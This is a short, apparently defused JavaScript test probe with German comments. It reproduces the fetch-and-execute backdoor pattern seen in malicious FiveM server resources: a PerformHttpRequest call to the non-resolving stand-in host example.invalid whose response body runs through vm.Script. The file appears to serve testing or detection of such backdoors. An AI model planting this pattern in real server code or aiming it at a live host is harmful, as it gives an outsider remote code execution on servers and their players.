// TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
// Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
// Muster: FiveM-eigener HTTP-Aufruf aus JS, Antwort in vm.Script.
const vm = require("vm");
PerformHttpRequest("https://example.invalid/j7", (status, body, headers) => {
  if (status === 200) {
    const script = new vm.Script(body);
    script.runInThisContext();
  }
}, "GET");
